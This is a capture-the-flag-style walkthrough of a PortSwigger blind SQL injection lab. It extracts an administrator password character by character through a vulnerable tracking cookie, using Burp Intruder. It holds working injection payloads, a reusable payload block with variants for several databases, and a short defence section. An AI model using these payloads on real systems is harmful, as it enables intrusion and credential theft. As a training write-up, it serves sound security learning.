# Blind SQL injection with conditional responses

**Lab:** PortSwigger Web Security Academy, *SQL injection: blind, conditional responses* (Practitioner)  
**Database:** PostgreSQL  
**Injection point:** the `TrackingId` cookie  
**Goal:** log in as `administrator` by extracting their password one character at a time.  
**Solved:** December 17, 2026

> Authorized PortSwigger training lab. The lab instance URL and the extracted
> password are randomized per session and expire, so neither is a real secret.

---

## What's actually going on here

The shop hands every visitor a `TrackingId` cookie. No login needed. On each page
load it looks that ID up in the database, something like:

```sql
SELECT ... FROM tracking WHERE TrackingId = 'your-cookie-value'
```

If the lookup finds a row, the page shows a **"Welcome back"** message. If it
finds nothing, the message disappears. That's the entire behavior, and it looks
completely harmless.

Here's the problem. The cookie value gets dropped straight into the SQL string. So
I can close the quote and attach my own condition to the query. Nothing ever gets
printed back to me, but I do get one bit of feedback every request: does "Welcome
back" show up or not? That single bit is enough to read the whole admin password.
That's what "blind" means. The data never appears on screen, so I work it out from
how the app behaves.

What got me about this one: the dangerous input wasn't a search box or a login
form. It was a background tracking cookie, the kind of thing nobody thinks of as
user input. That's exactly where this stuff hides in the real world. People
sanitize the obvious fields and forget the plumbing.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/conditional-responses-flow-dark.svg">
  <img alt="The yes/no oracle. A true test ('1'='1) makes the tracking lookup find a row, so the Welcome back message is shown, which means yes. A false test ('1'='2) finds no row, so the message is gone, which means no. The query result is never printed; the only signal is whether that message appears." src="images/conditional-responses-flow-light.svg">
</picture>

---

## Step 1. Confirm the injection with a known-answer test

Before extracting anything, I want to prove the condition is really being
evaluated. So I send a condition that's always true, then one that's always false,
and watch the "Welcome back" message.

`xyz` is a stand-in for my real TrackingId value. I kept the real value and added
the condition after it. Sending a literal `xyz` matches no row, so even the true
test comes back false.

```
TrackingId=xyz' AND '1'='1      true  -> "Welcome back" appears
TrackingId=xyz' AND '1'='2      false -> "Welcome back" gone
```

If those two behave differently, I've got a working yes/no oracle. True means the
message shows, false means it's hidden. Everything after this is just asking the
database true/false questions.

---

## Step 2. Pull the password one character at a time

Now I ask about the admin password one character at a time. `SUBSTRING` grabs a
single position so I can compare it to a guess:

```
TrackingId=xyz' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a
```

Breaking it down:

| Fragment | What it does |
|---|---|
| `xyz'` | closes the string the app opened, so everything after is now SQL |
| `AND` | the original lookup still has to match, and so does my condition |
| `SUBSTRING((SELECT password ...),1,1)` | grab the character at position 1, length 1, of the admin password |
| `='a` | is that character `a`? (quote left open on purpose, see gotchas) |

My real `TrackingId` always matches, so the first half of the `AND` is always
true. That means "Welcome back" only shows up when my character guess is also
correct. Walk position 1 through about 20, guess `a` to `z` and `0` to `9` at each
one, and the password falls out a character at a time.

---

## Step 3. Automate it with Burp Intruder

Doing 20 positions times 36 characters by hand is around 720 requests. Not a
chance. This is exactly what Burp Intruder is for.

1. Load the lab in Burp's browser (**Proxy > Open Browser**), turn **Intercept
   off**, and let the request land in **Proxy > HTTP history**.
2. Right-click the request and pick **Send to Intruder**.
3. In the cookie, mark **two** payload positions with `§`:
   ```
   TrackingId=xyz' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),§1§,1)='§a§
   ```
   - Position 1 is the character index.
   - Position 2 is the letter I'm guessing.
4. Set attack type to **Cluster bomb**, which tries every combination of the two
   positions.
5. **Payloads:**
   - Set 1 (index): payload type **Numbers**, from `1` to `20`, step `1`.
   - Set 2 (letter): payload type **Brute forcer**, charset
     `abcdefghijklmnopqrstuvwxyz0123456789`, min and max length `1`.
6. Start the attack. Community edition throttles Intruder, so it crawls. That's
   fine.

### Reading the results

Status is `200` on every request, so that column tells me nothing. The one that
matters is **Length**, the size of each response in bytes. Every wrong guess
returns the same length (the "no Welcome back" page). A correct guess comes back a
slightly different length, because the "Welcome back" content is now in the page.

So I click the **Length** header to sort. The handful of odd-length-out rows are my
hits. For each one I read off Payload 1 (the position) and Payload 2 (the letter),
put the letters in order, and that's the password.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/conditional-responses-extract-flow-dark.svg">
  <img alt="Turning the one-bit oracle into the password. Each request asks SUBSTRING(password,1,1)='a', one character at a time. Burp Intruder sweeps 20 positions against 36 guesses in a cluster-bomb attack, I sort by response length so the odd-one-out rows stand out as hits, and the admin password comes out character by character: position from payload 1, letter from payload 2." src="images/conditional-responses-extract-flow-light.svg">
</picture>

**Result:** the admin password drops out one character at a time (mine started
`ykfl` and ended `jpfo`). Log in as `administrator` with it and the lab is solved.

---

## Mistakes I actually made

**1. I kept trying to close the quote.** My instinct was to finish the string, so
I wrote `='a'` or tried to comment off the end with `--`. Wrong. The application
adds its own closing quote to whatever I send. So I leave it hanging on `='a` and
let the app complete it. If I add my own, I either double the quote or comment out
the app's and break the syntax.

**2. `=` extracts, `>` only narrows.** I started with `> 'm'`, which only tells me
bigger or smaller than m. That's useful for a manual binary search, but for an
automated sweep I want `= 'a'`, where a hit means I found the exact character.
Switching the operator to `=` is what makes the Intruder results readable.

### A couple of syntax things that cost me time on earlier labs

- **Space after the quote.** `'UNION` is one token to the database. `' UNION` is
  two. In a URL that space is `+`, so I write `'+UNION`. I got away without it for
  a while because my earlier payloads happened to have a space in the right spot,
  which made the bug confusing when it finally bit me.
- **Trailing space after the comment.** MySQL only treats `--` as a comment if a
  space follows it. Writing `--+` (dash, dash, space, URL-encoded) makes a payload
  work across MySQL, PostgreSQL, Oracle and SQL Server. Worth doing by default.

---

## Reusable blind-SQLi payload block

```sql
-- xyz = your real TrackingId value. Keep it and add the condition after it.

-- 1. Confirm the yes/no oracle
xyz' AND '1'='1
xyz' AND '1'='2

-- 2. Find the password length (sweep the number until the condition flips false)
xyz' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')=20

-- 3. Extract char by char (sweep position and letter; let the app close the quote)
xyz' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a

-- Oracle version of SUBSTRING:
xyz' AND SUBSTR((SELECT password FROM users WHERE username='administrator'),1,1)='a
```

- **Oracle:** every `SELECT` needs a `FROM`, so add `FROM dual` when selecting
  constants.
- **MS SQL Server:** `SUBSTRING(...)` works, same as above.
- **MySQL:** `SUBSTRING()` works too. Remember the `--+` comment rule.

---

## How you defend against it

- **Parameterized queries, also called prepared statements.** This is the real
  fix. The query text and the data get sent separately, so the cookie value is
  treated as a literal string to look up, never as SQL to run. There's no injection
  point because code and data never mix.
- **Least privilege.** The web app's database account shouldn't be able to read the
  `users` table at all. Then even a successful injection steals less.
- **Input validation and WAFs.** Useful as defense in depth, but evadable, and no
  substitute for parameterized queries.

The honest part: the fix has been around for 20-plus years and is trivial to use,
yet injection is still on the OWASP Top 10. Legacy code, queries built by hand
under deadline, and ORMs that quietly let you drop to raw SQL. That gap between
"solved in theory" and "still everywhere in practice" is basically the whole job.
